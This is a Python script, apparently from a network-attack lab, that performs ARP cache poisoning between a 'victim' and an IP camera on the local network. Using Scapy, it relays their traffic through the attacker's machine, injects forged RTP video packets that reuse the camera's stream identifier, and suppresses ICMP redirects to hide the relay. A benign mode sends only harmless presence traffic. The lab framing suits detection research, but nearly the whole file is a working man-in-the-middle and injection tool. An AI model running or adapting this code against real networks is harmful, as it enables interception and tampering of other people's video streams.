#!/usr/bin/env python3
"""Userspace ARP cache-poisoning RTP relay/injector for the rtp-video-injection lab.

No kernel forwarding is involved: after poisoning both ARP caches, Scapy reads
frames addressed to the attacker's MAC and emits the same IP packet again with
the Ethernet destination of the real endpoint. While relaying the camera's
stream, the attacker copies one RTP payload from that generated test-pattern
stream and emits a short burst with a far-future sequence/timestamp but the
same SSRC. That is deterministic wire evidence of video-stream injection; no
real video or personal data is used."""
import fcntl
import os
import socket
import struct
import subprocess
import sys
import threading
import time

VICTIM_IP = os.environ.get("VICTIM_IP", "192.0.2.10")
CAMERA_IP = os.environ.get("CAMERA_IP", "192.0.2.20")
VICTIM_MAC = os.environ.get("VICTIM_MAC", "02:00:00:00:00:10").lower()
CAMERA_MAC = os.environ.get("CAMERA_MAC", "02:00:00:00:00:20").lower()
ATTACKER_IP = os.environ.get("ATTACKER_IP", "192.0.2.30")
ATTACKER_MAC = os.environ.get("ATTACKER_MAC", "02:00:00:00:00:30").lower()
DIRECT_SECONDS = float(os.environ.get("DIRECT_SECONDS", "5"))
RELAY_SECONDS = float(os.environ.get("RELAY_SECONDS", "10"))
POISON_INTERVAL = float(os.environ.get("POISON_INTERVAL", "0.7"))
MIN_RELAYED_CAMERA = int(os.environ.get("MIN_RELAYED_CAMERA", "20"))
INJECT_COUNT = int(os.environ.get("INJECT_COUNT", "8"))
INJECT_FIRST_SEQ = int(os.environ.get("INJECT_FIRST_SEQ", "60000"))
INJECT_TIMESTAMP = int(os.environ.get("INJECT_TIMESTAMP", str(0x60000000)))
INJECT_INTERVAL = float(os.environ.get("INJECT_INTERVAL", "0.04"))
RTP_PAYLOAD_TYPE = int(os.environ.get("RTP_PAYLOAD_TYPE", "96"))
IFACE = os.environ.get("IFACE", "eth0")


def set_mac(mac, ifname=IFACE):
    octets = bytes(int(part, 16) for part in mac.split(":"))
    if len(octets) != 6:
        raise ValueError(f"bad MAC address {mac!r}")
    ifreq = struct.pack("16sH6B8s", ifname.encode(), socket.AF_UNIX, *octets, b"\x00" * 8)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        fcntl.ioctl(sock.fileno(), 0x8924, ifreq)   # SIOCSIFHWADDR
    finally:
        sock.close()


def relay_endpoint(ip_src, ip_dst, eth_src, eth_dst):
    """Return (destination MAC, direction) for a victim/camera IP frame sent to the attacker MAC."""
    eth_src, eth_dst = eth_src.lower(), eth_dst.lower()
    if eth_dst != ATTACKER_MAC:
        return None
    if ip_src == CAMERA_IP and ip_dst == VICTIM_IP and eth_src == CAMERA_MAC:
        return VICTIM_MAC, "camera-to-victim"
    if ip_src == VICTIM_IP and ip_dst == CAMERA_IP and eth_src == VICTIM_MAC:
        return CAMERA_MAC, "victim-to-camera"
    return None


def parse_rtp(data):
    """Parse a basic RTP packet and return its header fields plus payload.

    Returns None for non-RTP input. The parser handles the RTP header CSRC and
    extension length so the copied payload excludes every header byte."""
    if len(data) < 13 or data[0] >> 6 != 2:
        return None
    csrc_count = data[0] & 0x0f
    has_extension = bool(data[0] & 0x10)
    header_len = 12 + 4 * csrc_count
    if len(data) < header_len + 1:
        return None
    if has_extension:
        if len(data) < header_len + 4:
            return None
        extension_len = struct.unpack("!H", data[header_len + 2:header_len + 4])[0]
        header_len += 4 + extension_len * 4
    if len(data) <= header_len:
        return None
    marker = bool(data[1] & 0x80)
    payload_type = data[1] & 0x7f
    seq, timestamp, ssrc = struct.unpack("!HII", data[2:12])
    return {
        "seq": seq,
        "timestamp": timestamp,
        "ssrc": ssrc,
        "payload_type": payload_type,
        "marker": marker,
        "payload": data[header_len:],
    }


def build_rtp_header(payload_type, seq, timestamp, ssrc, marker=False):
    """Build a fixed twelve-byte RTP v2 header without CSRCs or extensions."""
    second = (payload_type & 0x7f) | (0x80 if marker else 0)
    return struct.pack("!BBHII", 0x80, second, seq & 0xffff, timestamp & 0xffffffff, ssrc & 0xffffffff)


def announce_presence(sendp, Ether, ARP):
    """Truthfully announce the attacker's own binding, as a quiet host can when it joins."""
    frame = (Ether(src=ATTACKER_MAC, dst="ff:ff:ff:ff:ff:ff") /
             ARP(op=2, hwsrc=ATTACKER_MAC, psrc=ATTACKER_IP,
                 hwdst="ff:ff:ff:ff:ff:ff", pdst=ATTACKER_IP))
    for _ in range(3):
        sendp(frame, iface=IFACE, verbose=False)
        time.sleep(0.3)


def probe_victim(sendp, Ether, IP, ICMP):
    """Send the same harmless ICMP probe in both modes, so the attacker host is visible by its IP."""
    frame = (Ether(src=ATTACKER_MAC, dst=VICTIM_MAC) /
             IP(src=ATTACKER_IP, dst=VICTIM_IP) / ICMP() / b"rtp-injection-presence")
    for _ in range(2):
        sendp(frame, iface=IFACE, verbose=False)
        time.sleep(0.2)


def run_benign():
    from scapy.all import ARP, Ether, ICMP, IP, sendp

    set_mac(ATTACKER_MAC)
    announce_presence(sendp, Ether, ARP)
    time.sleep(DIRECT_SECONDS)
    probe_victim(sendp, Ether, IP, ICMP)
    time.sleep(RELAY_SECONDS)
    print("benign: RTSP/RTP stream left direct; no poisoning, relay or injection", flush=True)
    return 0


def suppress_icmp_redirects():
    """Keep the kernel's redirect side effect out of the userspace relay's trace."""
    subprocess.run(["iptables", "-A", "OUTPUT", "-p", "icmp", "--icmp-type", "redirect", "-j", "DROP"],
                   check=True)


def run_attack():
    from scapy.all import ARP, Ether, ICMP, IP, UDP, Raw, sendp, sniff

    set_mac(ATTACKER_MAC)
    suppress_icmp_redirects()
    announce_presence(sendp, Ether, ARP)
    print(f"attack: direct stream for {DIRECT_SECONDS:g}s before poisoning", flush=True)
    time.sleep(DIRECT_SECONDS)
    probe_victim(sendp, Ether, IP, ICMP)
    stop = threading.Event()

    def poison():
        replies = (
            Ether(src=ATTACKER_MAC, dst=VICTIM_MAC) /
            ARP(op=2, hwsrc=ATTACKER_MAC, psrc=CAMERA_IP, hwdst=VICTIM_MAC, pdst=VICTIM_IP),
            Ether(src=ATTACKER_MAC, dst=CAMERA_MAC) /
            ARP(op=2, hwsrc=ATTACKER_MAC, psrc=VICTIM_IP, hwdst=CAMERA_MAC, pdst=CAMERA_IP),
        )
        while not stop.is_set():
            for reply in replies:
                sendp(reply, iface=IFACE, verbose=False)
            stop.wait(POISON_INTERVAL)

    poisoner = threading.Thread(target=poison, daemon=True)
    poisoner.start()
    counts = {"camera-to-victim": 0, "victim-to-camera": 0}
    state = {"stream": None, "injection_started": False, "injection_thread": None, "injected": 0}
    state_lock = threading.Lock()
    deadline = time.monotonic() + RELAY_SECONDS

    def inject_burst(stream):
        print(
            "attack: injecting "
            f"{INJECT_COUNT} RTP packet(s) from learned camera stream "
            f"udp:{stream['sport']} -> udp:{stream['dport']} ssrc=0x{stream['ssrc']:08x}",
            flush=True,
        )
        for i in range(INJECT_COUNT):
            header = build_rtp_header(
                stream["payload_type"],
                INJECT_FIRST_SEQ + i,
                INJECT_TIMESTAMP + i * 3600,
                stream["ssrc"],
                marker=stream["marker"],
            )
            frame = (Ether(src=ATTACKER_MAC, dst=VICTIM_MAC) /
                     IP(src=CAMERA_IP, dst=VICTIM_IP) /
                     UDP(sport=stream["sport"], dport=stream["dport"]) /
                     Raw(load=header + stream["payload"]))
            sendp(frame, iface=IFACE, verbose=False)
            with state_lock:
                state["injected"] += 1
            time.sleep(INJECT_INTERVAL)

    def maybe_start_injection(pkt):
        udp = pkt[UDP]
        data = bytes(udp.payload)
        rtp = parse_rtp(data)
        if rtp is None or rtp["payload_type"] != RTP_PAYLOAD_TYPE:
            return
        with state_lock:
            if state["injection_started"]:
                return
            stream = {
                "sport": int(udp.sport),
                "dport": int(udp.dport),
                "ssrc": rtp["ssrc"],
                "payload_type": rtp["payload_type"],
                "marker": rtp["marker"],
                "payload": rtp["payload"],
            }
            state["stream"] = stream
            state["injection_started"] = True
        injection = threading.Thread(target=inject_burst, args=(stream,), daemon=True)
        state["injection_thread"] = injection
        injection.start()

    def forward(pkt):
        if not pkt.haslayer(Ether) or not pkt.haslayer(IP):
            return
        eth, ip = pkt[Ether], pkt[IP]
        relay = relay_endpoint(ip.src, ip.dst, eth.src, eth.dst)
        if relay is None:
            return
        dst_mac, direction = relay
        if direction == "camera-to-victim" and pkt.haslayer(UDP):
            maybe_start_injection(pkt)
        sendp(Ether(src=ATTACKER_MAC, dst=dst_mac) / ip.copy(), iface=IFACE, verbose=False)
        counts[direction] += 1

    while time.monotonic() < deadline:
        sniff(iface=IFACE, store=False, timeout=1, prn=forward)
    stop.set()
    poisoner.join(timeout=2)
    injection = state["injection_thread"]
    if injection is not None:
        injection.join(timeout=INJECT_COUNT * INJECT_INTERVAL + 2)
    print(
        "attack: relayed "
        + ", ".join(f"{n} {direction}" for direction, n in sorted(counts.items()))
        + f"; injected {state['injected']} RTP packet(s)",
        flush=True,
    )
    if counts["camera-to-victim"] < MIN_RELAYED_CAMERA:
        print("attack failed: too few relayed camera RTP frame(s)", file=sys.stderr, flush=True)
        return 1
    if state["injected"] < INJECT_COUNT:
        print("attack failed: injection burst incomplete", file=sys.stderr, flush=True)
        return 1
    return 0


if __name__ == "__main__":
    if len(sys.argv) != 2 or sys.argv[1] not in ("attack", "benign"):
        print("usage: rtp_mitm.py attack|benign", file=sys.stderr)
        sys.exit(2)
    sys.exit(run_attack() if sys.argv[1] == "attack" else run_benign())
